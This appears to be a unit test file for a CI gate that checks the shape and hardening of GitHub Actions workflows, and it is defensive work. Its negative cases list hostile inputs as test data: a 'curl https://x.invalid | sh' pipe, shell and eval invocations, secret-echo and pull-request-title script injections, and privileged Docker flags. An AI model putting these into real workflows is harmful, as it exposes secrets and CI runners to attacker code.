"""gate.py workflow-pin (dashboard.yml) and the option D shape rules (dashboard-trusted.yml), plus the YAML subset reader."""
import io
import pathlib
import sys
import unittest
import urllib.error

ROOT = pathlib.Path(__file__).resolve().parents[3]
if str(ROOT) not in sys.path:
    sys.path.append(str(ROOT))

from tools.dashboard import gate  # noqa: E402
from tools.dashboard.tests.gate_support import (DOCKER_HEAD, SHA, SHA2, good_dashboard_yml, good_trusted_yml, neg)  # noqa: E402

GOOD = good_dashboard_yml()
GOOD_TRUSTED = good_trusted_yml()


def wf(text, template='follow', skip_tags=True, fetch=None):
    """Judge dashboard.yml text. By default the template follows the file, so only the shape rules can fire."""
    tree = gate.MemTree({gate.WORKFLOW_PATH: text})
    masked, _ = gate.mask_workflow(text)
    rep = gate.Report()
    gate.check_workflow_pin(tree, rep, masked if template == 'follow' else template, skip_tags=skip_tags, fetch=fetch)
    return rep


def wt(text):
    rep = gate.Report()
    gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: text}), rep)
    return rep


class Yaml(unittest.TestCase):
    def test_real_workflows_parse(self):
        for name in ('pr.yml', 'ci-baselines.yml'):
            doc = gate.parse_yaml((ROOT / '.github/workflows' / name).read_text())
            self.assertIn('jobs', doc)

    def test_subset_features(self):
        doc = gate.parse_yaml('a: 1\nb: [x, "y z", \'w\']\nc: {}\nd:\n  - e: 1\n    f: [1, 2]\n  - g\nh: |\n  line1\n  line2\ni: ${{ x }} # c\nj: "q: r"\n')
        self.assertEqual(doc, {'a': 1, 'b': ['x', 'y z', 'w'], 'c': {}, 'd': [{'e': 1, 'f': [1, 2]}, 'g'], 'h': 'line1\nline2\n', 'i': '${{ x }}', 'j': 'q: r'})

    @neg('WF-PARSE')
    def test_unsupported_yaml_fails_closed(self):
        for text in ('a: &x 1\nb: *x\n', 'a: !!str 1\n', 'a: 1\na: 2\n', 'a:\n\t- b\n', 'a: [1, 2\n', 'a: "x\n', 'x: y: z\n', '<<: {a: 1}\n', '? a\n: b\n',
                     'a: 1\n---\nb: 2\n', 'a: b\n c: d\n'):
            with self.assertRaises(gate.YamlError, msg=text):
                gate.parse_yaml(text)
        rep = wf(GOOD.replace('name: oc-sandbox dashboard', 'name: &x oc-sandbox dashboard', 1))
        self.assertIn('WF-PARSE', rep.ids())
        return rep


TC_ANCHOR = '      - run: /usr/bin/python3 -I -B base/tools/dashboard/gate.py plan --toolchain-changed'


def add_tc_step(text, step):
    """Insert a step before the one step of the toolchain-changed job."""
    assert TC_ANCHOR in text
    return text.replace(TC_ANCHOR, step + TC_ANCHOR, 1)


class WorkflowPin(unittest.TestCase):
    def test_good_workflow_passes(self):
        self.assertEqual(wf(GOOD).findings, [])

    def test_real_sha_and_comment_are_masked(self):
        masked, pins = gate.mask_workflow(GOOD)
        self.assertIn('actions/checkout@<SHA> # <TAG>', masked)
        self.assertEqual(pins[0], gate.CHECKOUT_PIN)
        self.assertEqual(gate.mask_workflow(good_dashboard_yml(SHA2, 'v7.0.2'))[0], masked)

    @neg('WF-TEMPLATE')
    def test_text_must_equal_the_template_after_masking(self):
        template = gate.mask_workflow(GOOD)[0]
        for mutated in (GOOD.replace('timeout-minutes: 15', 'timeout-minutes: 16'), GOOD + '# extra\n', GOOD.replace('--rm', '--rm  ', 1),
                        GOOD.replace('persist-credentials: false', 'persist-credentials: true')):
            self.assertIn('WF-TEMPLATE', wf(mutated, template).ids())
        return wf(GOOD + 'x: 1\n', template)

    @neg('WF-FORBIDDEN')
    def test_forbidden_command_strings(self):
        for new in ('npx vitest', 'npm test', 'npm update', 'npm audit fix', 'npm install left-pad', 'vite build', 'vite preview', 'playwright install',
                    'npm i --force'):
            self.assertIn('WF-FORBIDDEN', wf(add_tc_step(GOOD, '      - run: ' + new + '\n')).ids(), new)
        return wf(add_tc_step(GOOD, '      - run: npx vitest\n'))

    def test_each_base_call_removed_fails(self):
        template = gate.mask_workflow(GOOD)[0]
        for name in gate.JUDGES:
            line = '          ' + gate.judge_line('base', name) + '\n'
            mutated = GOOD.replace(line, '', 1)
            self.assertIn('WF-TEMPLATE', wf(mutated, template).ids(), name)
            self.assertIn('WF-JUDGE-ORDER', wf(mutated).ids(), name)

    @neg('WF-USES')
    def test_actions_are_pinned_checkouts_only(self):
        pin = 'actions/checkout@%s # v7.0.1' % SHA
        for new in ('actions/checkout@v7', 'actions/checkout@%s' % SHA, 'actions/checkout@%s # latest' % SHA, 'actions/setup-python@%s # v5.0.0' % SHA,
                    'evil/checkout@%s # v7.0.1' % SHA, 'docker://alpine:3', './local-action', 'actions/checkout@%s # v7.0.1 extra' % SHA,
                    'actions/checkout@%s # v7.0.1' % SHA[:39], 'actions/checkout@%s # v7.0.1' % SHA2, 'actions/checkout@%s # v1.0.0' % SHA):
            self.assertIn('WF-USES', wf(GOOD.replace(pin, new, 1)).ids(), new)
        job_level = GOOD.replace('  toolchain-changed:\n    needs: gate\n', '  toolchain-changed:\n    needs: gate\n    uses: ./.github/workflows/x.yml\n')
        self.assertIn('WF-USES', wf(job_level).ids())
        return wf(GOOD.replace(pin, 'actions/checkout@v7', 1))

    @neg('WF-CHECKOUT')
    def test_checkout_credentials(self):
        self.assertIn('WF-CHECKOUT', wf(GOOD.replace('persist-credentials: false', 'persist-credentials: true')).ids())
        return wf(GOOD.replace('        with:\n          persist-credentials: false\n', '', 1))

    @neg('WF-TRIGGER')
    def test_triggers(self):
        for old, new in (('pull_request:', 'pull_request_target:'), ('branches: [main]', 'branches: [main, dev]'),
                         ('types: [opened, synchronize, reopened, edited]', 'types: [opened, synchronize, reopened]'),
                         ('on:\n  pull_request:', 'on:\n  push:\n    branches: [main]\n  pull_request:'),
                         ('    branches: [main]\n', '    branches: [main]\n    paths: [x]\n')):
            self.assertIn('WF-TRIGGER', wf(GOOD.replace(old, new, 1)).ids(), new)
        return wf(GOOD.replace('pull_request:', 'pull_request_target:', 1))

    @neg('WF-PERMISSIONS')
    def test_permissions(self):
        self.assertIn('WF-PERMISSIONS', wf(GOOD.replace('permissions: {}\ndefaults', 'permissions: read-all\ndefaults')).ids())
        self.assertIn('WF-PERMISSIONS', wf(GOOD.replace('      contents: read\n', '      contents: write\n', 1)).ids())
        self.assertIn('WF-PERMISSIONS', wf(GOOD.replace('      contents: read\n', '      contents: read\n      id-token: write\n', 1)).ids())
        return wf(GOOD.replace('    timeout-minutes: 2\n    permissions: {}\n', '    timeout-minutes: 2\n    permissions: write-all\n'))

    @neg('WF-TIMEOUT')
    def test_timeouts(self):
        self.assertIn('WF-TIMEOUT', wf(GOOD.replace('    timeout-minutes: 15\n', '', 1)).ids())
        self.assertIn('WF-TIMEOUT', wf(GOOD.replace('timeout-minutes: 25', 'timeout-minutes: 30')).ids())
        self.assertIn('WF-TIMEOUT', wf(GOOD.replace('timeout-minutes: 2\n', 'timeout-minutes: 0\n')).ids())
        return wf(GOOD.replace('    timeout-minutes: 5\n', ''))

    @neg('WF-JOBS')
    def test_job_set_and_runner(self):
        self.assertIn('WF-JOBS', wf(GOOD + '  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n').ids())
        self.assertIn('WF-JOBS', wf(GOOD.replace('  toolchain-changed:', '  toolchain-changedx:')).ids())
        for runner in ('self-hosted', '[self-hosted, linux]', 'ubuntu-latest', 'ubuntu-selfhosted-pool', 'ubuntu-22.04'):
            self.assertIn('WF-JOBS', wf(GOOD.replace('runs-on: ubuntu-24.04', 'runs-on: ' + runner, 1)).ids(), runner)
        return wf(GOOD.replace('runs-on: ubuntu-24.04', 'runs-on: [self-hosted, linux]', 1))

    @neg('WF-FORBIDDEN')
    def test_forbidden_keys_and_text(self):
        for old, new in (('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    continue-on-error: true\n'),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    environment: prod\n'),
                         (TC_ANCHOR, '      - run: echo ${{ secrets.TOKEN }}\n' + TC_ANCHOR),
                         (TC_ANCHOR, '      - run: echo hi >> $GITHUB_ENV\n' + TC_ANCHOR),
                         (TC_ANCHOR, '      - run: echo NODE_OPTIONS\n' + TC_ANCHOR),
                         (TC_ANCHOR, '      - uses: actions/cache@%s # v4.0.0\n' % SHA + TC_ANCHOR),
                         (TC_ANCHOR, '      - uses: actions/setup-node@%s # v4.0.0\n' % SHA + TC_ANCHOR),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    services:\n      db: {}\n'),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    container: ubuntu\n'),
                         ('permissions: {}\ndefaults', 'permissions: {}\nsecrets: inherit\ndefaults')):
            self.assertIn('WF-FORBIDDEN', wf(GOOD.replace(old, new, 1)).ids(), new)
        return wf(add_tc_step(GOOD, '      - run: echo hi >> $GITHUB_ENV\n'))

    @neg('WF-NODE-ENV')
    def test_node_variables(self):
        for new in ('      - run: export NODE_PATH=/x\n', '      - run: echo hi\n        env:\n          NODE_ENV: production\n',
                    '      - run: NODE_EXTRA_CA_CERTS=/x echo\n'):
            self.assertIn('WF-NODE-ENV', wf(add_tc_step(GOOD, new)).ids(), new)
        self.assertNotIn('WF-NODE-ENV', wf(add_tc_step(GOOD, '      - run: env | grep -c "^NODE_"\n')).ids())
        return wf(add_tc_step(GOOD, '      - run: export NODE_PATH=/x\n'))

    @neg('WF-NEEDS')
    def test_required_job_and_toolchain_changed_wiring(self):
        for old, new in (('needs: [gate, checks]', 'needs: [gate]'), ('needs: [gate, checks]', 'needs: [gate, checks, toolchain-changed]'),
                         ('if: ${{ always() }}', 'if: success()'), ('name: oc-sandbox dashboard / required', 'name: required'),
                         ('  toolchain-changed:\n    needs: gate', '  toolchain-changed:\n    needs: [gate, checks]')):
            self.assertIn('WF-NEEDS', wf(GOOD.replace(old, new, 1)).ids(), new)
        return wf(GOOD.replace('needs: [gate, checks]', 'needs: [gate, checks, toolchain-changed]'))

    @neg('WF-JUDGE-ORDER')
    def test_judges_run_before_head_code(self):
        early = '      - name: Early head code\n        run: /usr/bin/python3 -I -B head/tools/dashboard/toolchain.py validate\n'
        rep = wf(GOOD.replace('      - name: Judges from base\n', early + '      - name: Judges from base\n', 1))
        self.assertIn('WF-JUDGE-ORDER', rep.ids())
        self.assertIn('WF-JUDGE-ORDER', wf(GOOD.replace('base/tools/dashboard/gate.py register', 'head/tools/dashboard/gate.py register', 1)).ids())
        self.assertIn('WF-JUDGE-ORDER', wf(GOOD.replace('/usr/bin/python3 -I -B base/tools/dashboard/gate.py agent-config', 'python3 base/tools/dashboard/gate.py agent-config', 1)).ids())
        return rep

    @neg('WF-BOOTSTRAP')
    def test_bootstrap_fallback_only_when_base_lacks_the_workflow(self):
        head_line = gate.judge_line('head', 'agent-config')
        step = '      - name: Judges from base\n        run: |\n'
        guarded = GOOD.replace(step, step + '          ' + gate.BOOTSTRAP_GUARD_LINE + '\n          ' + head_line + '\n', 1)
        self.assertNotIn('WF-BOOTSTRAP', wf(guarded).ids())
        for bad in ('          ' + head_line + '\n',
                    '          if git -C base cat-file -e HEAD:.github/workflows/dashboard.yml; then G=base; else G=head; fi\n          ' + head_line + '\n',
                    '          ' + gate.BOOTSTRAP_GUARD_LINE + '\n          echo x\n          ' + head_line + '\n',
                    '          if git -C base cat-file -e HEAD:.github/workflows/dashboard.yml; then true; fi\n          ' + head_line + '\n'):
            rep = wf(GOOD.replace(step, step + bad, 1))
            self.assertIn('WF-BOOTSTRAP', rep.ids(), bad)
        token = guarded.replace('      - name: Judges from base\n', '      - name: Judges from base\n        env:\n          GH_TOKEN: ${{ github.token }}\n', 1)
        self.assertIn('WF-BOOTSTRAP', wf(token).ids())
        return wf(GOOD.replace(step, step + '          ' + head_line + '\n', 1))

    @neg('WF-PLAN-FIRST')
    def test_checks_starts_with_plan_from_base_and_ignores_gate_outputs(self):
        plan = '      - name: Plan from base\n        run: ' + gate.judge_line('base', 'plan') + '\n'
        self.assertIn('WF-PLAN-FIRST', wf(GOOD.replace(plan, '')).ids())
        head_plan = GOOD.replace(plan, plan.replace('base/tools', 'head/tools'))
        self.assertIn('WF-PLAN-FIRST', wf(head_plan).ids())
        reads = GOOD.replace('      - name: Install\n', "      - name: Install\n        if: ${{ needs.gate.outputs.t_dep == 'true' }}\n", 1)
        self.assertIn('WF-PLAN-FIRST', wf(reads).ids())
        reads2 = GOOD.replace('      - name: Install\n', '      - name: Install\n        if: ${{ steps.p.outputs.t_dep }}\n', 1)
        self.assertIn('WF-PLAN-FIRST', wf(reads2).ids())
        return wf(GOOD.replace(plan, ''))

    @neg('WF-DOCKER-FLAGS')
    def test_docker_run_flags(self):
        for flag in ('--rm ', '--label dashboard-run=$GITHUB_RUN_ID ', '--cap-drop=all ', '--security-opt no-new-privileges ', '--read-only ', '--tmpfs /tmp ',
                     '--pids-limit 1024 ', '--memory 4g ', '--user "$(id -u):$(id -g)" ', 'timeout --signal=KILL 600 '):
            mutated = GOOD.replace(flag, '', 1)
            self.assertIn('WF-DOCKER-FLAGS', wf(mutated).ids(), flag)
        for old, new in (('--network=none', '--network=host'), ('--network=none ', ''), ('--read-only', '--read-only --privileged'),
                         ('--read-only', '--read-only --cap-add=SYS_ADMIN'), ('--read-only', '--read-only --pid=host'),
                         ('--read-only', '--read-only --security-opt seccomp=unconfined'), ('--read-only', '--read-only --device /dev/fuse'),
                         ('-v $RUNNER_TEMP/app:/app', '-v $GITHUB_WORKSPACE:/app'), ('-v $RUNNER_TEMP/app:/app', '-v ${{ github.workspace }}:/app'),
                         ('-v $RUNNER_TEMP/app:/app', '-v $PWD:/app'), ('-v $RUNNER_TEMP/app:/app', '-v /var/run/docker.sock:/s'),
                         ('-v $RUNNER_TEMP/app:/app', '--mount type=bind,src=.,dst=/app'), ('dashboard-userspace:ci', 'img')):
            self.assertIn('WF-DOCKER-FLAGS', wf(GOOD.replace(old, new, 1) if old != '--network=none ' else GOOD.replace(old, new, 1)).ids(), (old, new))
        self.assertIn('WF-DOCKER-FLAGS', wf(GOOD.replace('      - name: Cleanup', '      - name: x\n        run: docker exec c sh\n      - name: Cleanup')).ids())
        self.assertEqual(wf(GOOD).findings, [])
        return wf(GOOD.replace('--network=none ', '', 1))

    @neg('WF-ORDER')
    def test_no_host_step_after_the_first_package_code_container(self):
        host = GOOD.replace('      - name: Cleanup', '      - name: Host step\n        run: echo after\n      - name: Cleanup')
        self.assertIn('WF-ORDER', wf(host).ids())
        action = GOOD.replace('      - name: Cleanup', '      - uses: actions/checkout@%s # v7.0.1\n        with:\n          persist-credentials: false\n      - name: Cleanup' % SHA)
        self.assertIn('WF-ORDER', wf(action).ids())
        not_last = GOOD + ''
        not_last = GOOD.replace('        run: ' + gate.CLEANUP_LINE + '\n', '        run: ' + gate.CLEANUP_LINE + '\n      - name: Late\n        run: echo late\n', 1)
        self.assertIn('WF-ORDER', wf(not_last).ids())
        self.assertIn('WF-ORDER', wf(GOOD.replace('        if: always()\n', '', 1)).ids())
        self.assertIn('WF-ORDER', wf(GOOD.replace(gate.CLEANUP_LINE, '/usr/bin/docker rm -f $(docker ps -aq)')).ids())
        another = GOOD.replace('      - name: Cleanup', '      - name: Hygiene\n        run: ' + DOCKER_HEAD % '--network=none ' + '-v $RUNNER_TEMP/app:/app dashboard-userspace:ci npm run lint --workspaces=false' + '\n      - name: Cleanup')
        self.assertNotIn('WF-ORDER', wf(another).ids())
        return wf(host)

    @neg('WF-WORKSPACES')
    def test_npm_calls_carry_workspaces_false(self):
        for old, new in (('npm ci --workspaces=false', 'npm ci'), ('npm run check --workspaces=false', 'npm run check --workspaces=false && npm ls --all'),
                         ('npm ci --workspaces=false', 'npm audit signatures')):
            self.assertIn('WF-WORKSPACES', wf(GOOD.replace(old, new, 1)).ids(), new)
        self.assertEqual(wf(GOOD).findings, [])
        return wf(GOOD.replace('npm ci --workspaces=false', 'npm ci'))

    def test_template_itself_is_judged_when_it_differs(self):
        """Head's own template files get the shape rules whenever they differ from base's."""
        broken = GOOD.replace('timeout-minutes: 25', 'timeout-minutes: 99')
        current = gate.mask_workflow(GOOD)[0]
        templates = gate.Templates(current, None, gate.TEMPLATE_PATH, gate.TEMPLATE_PATH + '.next')
        tree = gate.MemTree({gate.WORKFLOW_PATH: GOOD, gate.TEMPLATE_PATH: gate.mask_workflow(broken)[0]})
        rep = gate.Report()
        gate.check_workflow_pin(tree, rep, templates, skip_tags=True)
        self.assertTrue(any(f[1] == gate.TEMPLATE_PATH and f[0] == 'WF-TIMEOUT' for f in rep.findings), rep.findings)
        self.assertFalse(any(f[0] == 'WF-USES' for f in rep.findings))

    def test_missing_workflow_passes_and_missing_template_cannot_check(self):
        rep = gate.Report()
        gate.check_workflow_pin(gate.MemTree({'a': 'x'}), rep, None)
        self.assertEqual(rep.findings, [])
        with self.assertRaises(gate.CannotCheck):
            gate.check_workflow_pin(gate.MemTree({gate.WORKFLOW_PATH: GOOD}), gate.Report(), None)


class TagCheck(unittest.TestCase):
    def stub(self, table):
        calls = []

        def fetch(url, token=None):
            calls.append((url, token))
            value = table.get(url)
            if isinstance(value, Exception):
                raise value
            if value is None:
                raise urllib.error.HTTPError(url, 404, 'nf', {}, io.BytesIO(b''))
            return value
        fetch.calls = calls
        return fetch

    BASE = 'https://api.github.com/repos/actions/checkout'

    def test_lightweight_tag_equal_to_the_sha_passes(self):
        fetch = self.stub({self.BASE + '/git/ref/tags/v7.0.1': {'object': {'type': 'commit', 'sha': SHA}}})
        rep = wf(GOOD, skip_tags=False, fetch=fetch)
        self.assertEqual(rep.findings, [])
        self.assertEqual(fetch.calls[0][0], self.BASE + '/git/ref/tags/v7.0.1')

    def test_annotated_tags_are_dereferenced(self):
        fetch = self.stub({self.BASE + '/git/ref/tags/v7.0.1': {'object': {'type': 'tag', 'sha': 'c' * 40}},
                           self.BASE + '/git/tags/' + 'c' * 40: {'object': {'type': 'commit', 'sha': SHA}}})
        self.assertEqual(wf(GOOD, skip_tags=False, fetch=fetch).findings, [])

    @neg('WF-TAG')
    def test_a_well_formed_sha_that_is_not_the_tags_commit_fails(self):
        fetch = self.stub({self.BASE + '/git/ref/tags/v7.0.1': {'object': {'type': 'commit', 'sha': SHA2}}})
        rep = wf(GOOD, skip_tags=False, fetch=fetch)
        self.assertIn('WF-TAG', rep.ids())
        annotated = self.stub({self.BASE + '/git/ref/tags/v7.0.1': {'object': {'type': 'tag', 'sha': 'c' * 40}},
                               self.BASE + '/git/tags/' + 'c' * 40: {'object': {'type': 'commit', 'sha': SHA2}}})
        self.assertIn('WF-TAG', wf(GOOD, skip_tags=False, fetch=annotated).ids())
        missing = self.stub({})
        self.assertIn('WF-TAG', wf(GOOD, skip_tags=False, fetch=missing).ids())
        return rep

    def test_network_failure_is_exit_2(self):
        fetch = self.stub({self.BASE + '/git/ref/tags/v7.0.1': OSError('offline')})
        with self.assertRaises(gate.CannotCheck):
            wf(GOOD, skip_tags=False, fetch=fetch)
        server = self.stub({self.BASE + '/git/ref/tags/v7.0.1': urllib.error.HTTPError('u', 500, 'x', {}, io.BytesIO(b''))})
        with self.assertRaises(gate.CannotCheck):
            wf(GOOD, skip_tags=False, fetch=server)

    def test_the_token_is_passed_and_the_agent_is_generic(self):
        fetch = self.stub({self.BASE + '/git/ref/tags/v7.0.1': {'object': {'type': 'commit', 'sha': SHA}}})
        gate.check_pin_tags([('actions/checkout', SHA, 'v7.0.1')], gate.Report(), token='tok', fetch=fetch)
        self.assertEqual(fetch.calls[0][1], 'tok')
        import inspect
        src = inspect.getsource(gate.fetch_json)
        self.assertIn("'User-Agent': 'dashboard-gate'", src)
        self.assertIn('ProxyHandler({})', src)


class TrustedWorkflow(unittest.TestCase):
    def test_good_workflow_passes(self):
        self.assertEqual(wt(GOOD_TRUSTED).findings, [])

    def test_absent_file_passes(self):
        rep = gate.Report()
        gate.check_trusted_workflow(gate.MemTree({'a': 'x'}), rep)
        self.assertEqual(rep.findings, [])

    def test_the_closed_workflow_list_includes_it(self):
        rep = gate.Report()
        gate.check_paths(gate.MemTree({gate.TRUSTED_PATH: 'x', '.github/workflows/other.yml': 'x'}), rep)
        self.assertEqual([f[1] for f in rep.findings], ['.github/workflows/other.yml'])

    @neg('WT-PARSE')
    def test_parse(self):
        self.assertIn('WT-PARSE', wt('a: &x 1\n').ids())
        self.assertIn('WT-PARSE', wt(GOOD_TRUSTED.replace('runs-on: ubuntu-24.04', 'runs-on: self-hosted')).ids())
        return wt('jobs: [\n')

    @neg('WT-TRIGGER')
    def test_triggers(self):
        for old, new in (('pull_request_target:', 'pull_request:'), ('branches: [main]', 'branches: [main, dev]'), ('branches: [main]', 'branches: ["**"]'),
                         ('types: [opened, synchronize, reopened, edited]', 'types: [opened, synchronize, reopened, edited, labeled]'),
                         ('types: [opened, synchronize, reopened, edited]', 'types: [opened]'),
                         ('on:\n  pull_request_target:', 'on:\n  workflow_dispatch:\n  pull_request_target:'), ('on:\n  pull_request_target:', 'on:\n  push:\n  pull_request_target:'),
                         ('on:\n  pull_request_target:', 'on:\n  schedule:\n    - cron: "0 0 * * *"\n  pull_request_target:'),
                         ('types: [opened, synchronize, reopened, edited]', 'types: [opened, synchronize, reopened, edited]\n    paths: [x]')):
            self.assertIn('WT-TRIGGER', wt(GOOD_TRUSTED.replace(old, new, 1)).ids(), new)
        return wt(GOOD_TRUSTED.replace('pull_request_target:', 'pull_request:', 1))

    @neg('WT-PERMISSIONS')
    def test_permissions(self):
        for old, new in (('permissions: {}\njobs', 'permissions:\n  contents: read\njobs'), ('      contents: read\n', '      contents: write\n'),
                         ('      contents: read\n', '      contents: read\n      pull-requests: write\n'), ('    permissions:\n      contents: read\n', '')):
            self.assertIn('WT-PERMISSIONS', wt(GOOD_TRUSTED.replace(old, new, 1)).ids(), new)
        return wt(GOOD_TRUSTED.replace('      contents: read\n', '      contents: write\n'))

    @neg('WT-TIMEOUT')
    def test_timeout(self):
        self.assertIn('WT-TIMEOUT', wt(GOOD_TRUSTED.replace('    timeout-minutes: 15\n', '')).ids())
        self.assertIn('WT-TIMEOUT', wt(GOOD_TRUSTED.replace('timeout-minutes: 15', 'timeout-minutes: 360')).ids())
        return wt(GOOD_TRUSTED.replace('    timeout-minutes: 15\n', ''))

    @neg('WT-CONCURRENCY')
    def test_per_pr_concurrency(self):
        no_group = GOOD_TRUSTED.replace('    concurrency:\n      group: oc-sandbox-dashboard-trusted-${{ github.event.pull_request.number }}\n      cancel-in-progress: false\n', '')
        self.assertIn('WT-CONCURRENCY', wt(no_group).ids())
        shared = GOOD_TRUSTED.replace('oc-sandbox-dashboard-trusted-${{ github.event.pull_request.number }}', 'dashboard-trusted')
        self.assertIn('WT-CONCURRENCY', wt(shared).ids())
        return wt(shared)

    @neg('WT-FORBIDDEN')
    def test_forbidden(self):
        for old, new in (('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    environment: copilot\n'),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    secrets: inherit\n'),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    uses: ./.github/workflows/x.yml\n'),
                         ('on:\n  pull_request_target:', 'on:\n  workflow_call:\n  pull_request_target:'),
                         ('          test "$(git rev-parse HEAD)"', '          echo ${{ secrets.TOKEN }}\n          test "$(git rev-parse HEAD)"'),
                         ('          persist-credentials: false', '          persist-credentials: false\n          allow-unsafe-pr-checkout: true'),
                         ('      - name: Test-merge', '      - uses: actions/cache@%s # v4.0.0\n      - name: Test-merge' % SHA),
                         ('      - name: Test-merge', '      - uses: actions/upload-artifact@%s # v4.0.0\n      - name: Test-merge' % SHA),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    continue-on-error: true\n'),
                         ('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    services:\n      s: {}\n')):
            self.assertIn('WT-FORBIDDEN', wt(GOOD_TRUSTED.replace(old, new, 1)).ids(), new)
        return wt(GOOD_TRUSTED.replace('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    environment: copilot\n'))

    @neg('WT-CHECKOUT')
    def test_checkout(self):
        for old, new in (('          persist-credentials: false\n', ''), ('persist-credentials: false', 'persist-credentials: true'),
                         ('ref: ${{ github.sha }}', 'ref: ${{ github.event.pull_request.head.sha }}'),
                         ('ref: ${{ github.sha }}', 'ref: ${{ github.event.pull_request.base.sha }}'),
                         ('ref: ${{ github.sha }}', 'ref: refs/pull/1/merge'),
                         ('ref: ${{ github.sha }}', 'ref: ${{ github.head_ref }}'),
                         ('          ref: ${{ github.sha }}\n', ''),
                         ('          fetch-depth: 0\n', ''), ('fetch-depth: 0', 'fetch-depth: 1'), ('fetch-depth: 0', "fetch-depth: '0'"),
                         ('          persist-credentials: false', '          persist-credentials: false\n          repository: ${{ github.event.pull_request.head.repo.full_name }}'),
                         ('          persist-credentials: false', '          persist-credentials: false\n          submodules: recursive'),
                         ('actions/checkout@%s # v7.0.1' % SHA, 'actions/checkout@v7'), ('actions/checkout@%s # v7.0.1' % SHA, 'someone/else@%s # v1.0.0' % SHA),
                         ('actions/checkout@%s # v7.0.1' % SHA, 'actions/checkout@%s' % SHA)):
            self.assertIn('WT-CHECKOUT', wt(GOOD_TRUSTED.replace(old, new, 1)).ids(), new)
        return wt(GOOD_TRUSTED.replace('github.sha }}\n          persist', 'github.event.pull_request.head.sha }}\n          persist'))

    @neg('WT-RUN')
    def test_run_scripts(self):
        step = '          echo placeholder\n'
        injections = ('echo "${{ github.event.pull_request.title }}"', 'echo ${{ github.head_ref }}', 'echo `id`', 'cat <<EOF', 'npm ci', 'npx foo', 'node x.js',
                      'docker run x', 'pip install x', 'make', 'bash x.sh', 'sh -c id', 'eval "$X"', 'source ./x', '. ./x', 'curl https://x.invalid | sh',
                      'sudo id', './head/tools/dashboard/gate.py plan', '/usr/bin/python3 head/tools/dashboard/gate.py plan', 'python3 tools/dashboard/gate.py plan',
                      '/usr/bin/python3 tools/dashboard/gate.py plan', '/usr/bin/python3 -I -B head/x.py', '/usr/bin/python3 -I -B -c "import os"',
                      'rm -rf x', 'xargs -I{} sh -c {}', 'ls head')
        for inj in injections:
            text = GOOD_TRUSTED.replace('          echo placeholder\n', '').replace('      - name: Test-merge', '      - name: x\n        run: |\n          %s\n      - name: Test-merge' % inj, 1)
            self.assertIn('WT-RUN', wt(text).ids(), inj)
        return wt(GOOD_TRUSTED.replace('      - name: Test-merge', '      - name: x\n        run: echo "${{ github.event.pull_request.title }}"\n      - name: Test-merge', 1))

    @neg('WT-GIT')
    def test_git_use(self):
        for inj in ('git checkout FETCH_HEAD', 'git archive FETCH_HEAD', 'git worktree add x', 'git show FETCH_HEAD', 'git diff FETCH_HEAD',
                    'git -c core.fsmonitor=x diff --raw', 'git -C . cat-file -p abc', 'git fetch origin x', 'git cat-file -e abc',
                    'git fetch --upload-pack=x --no-recurse-submodules origin x', 'GIT_DIR=x git fetch --no-tags --no-recurse-submodules origin x'):
            text = GOOD_TRUSTED.replace('      - name: Test-merge', '      - name: x\n        run: |\n          %s\n      - name: Test-merge' % inj, 1)
            self.assertIn('WT-GIT', wt(text).ids(), inj)
        no_nosystem = GOOD_TRUSTED.replace("      GIT_CONFIG_NOSYSTEM: '1'\n", '')
        self.assertIn('WT-GIT', wt(no_nosystem).ids())
        self.assertIn('WT-GIT', wt(GOOD_TRUSTED.replace("GIT_CONFIG_NOSYSTEM: '1'", "GIT_CONFIG_NOSYSTEM: '0'")).ids())
        return wt(no_nosystem)

    @neg('WT-JUDGE')
    def test_all_six_judges_run_over_the_merge_commit(self):
        for name in gate.JUDGES:
            line = [l for l in GOOD_TRUSTED.split('\n') if 'gate.py %s ' % name in l][0]
            self.assertIn('WT-JUDGE', wt(GOOD_TRUSTED.replace(line + '\n', '')).ids(), name)
        self.assertIn('WT-JUDGE', wt(GOOD_TRUSTED.replace('register --rev "$MERGE_SHA"', 'register')).ids())
        self.assertIn('WT-JUDGE', wt(GOOD_TRUSTED.replace('plan --base-rev "$MAIN_SHA" --rev "$MERGE_SHA"', 'plan --rev "$MERGE_SHA"')).ids())
        self.assertIn('WT-JUDGE', wt(GOOD_TRUSTED.replace('gate.py agent-config', 'gate.py checkout')).ids())
        return wt(GOOD_TRUSTED.replace('register --rev "$MERGE_SHA"', 'register'))

    @neg('WT-NAME')
    def test_names(self):
        self.assertIn('WT-NAME', wt(GOOD_TRUSTED.replace('name: oc-sandbox dashboard-trusted\n', 'name: trusted\n', 1)).ids())
        self.assertIn('WT-NAME', wt(GOOD_TRUSTED.replace('  required:\n', '  other:\n', 1)).ids())
        self.assertIn('WT-NAME', wt(GOOD_TRUSTED.replace('name: oc-sandbox dashboard-trusted / required', 'name: required')).ids())
        return wt(GOOD_TRUSTED.replace('name: oc-sandbox dashboard-trusted / required', 'name: required'))

    def test_dashboard_yml_may_not_be_the_trusted_workflow(self):
        """The trusted shape is judged only for the trusted file: a pull_request_target in dashboard.yml fails WF-TRIGGER and WF-FORBIDDEN."""
        rep = wf(GOOD.replace('pull_request:', 'pull_request_target:', 1))
        self.assertTrue({'WF-TRIGGER', 'WF-FORBIDDEN'} <= set(rep.ids()))


if __name__ == '__main__':
    unittest.main()
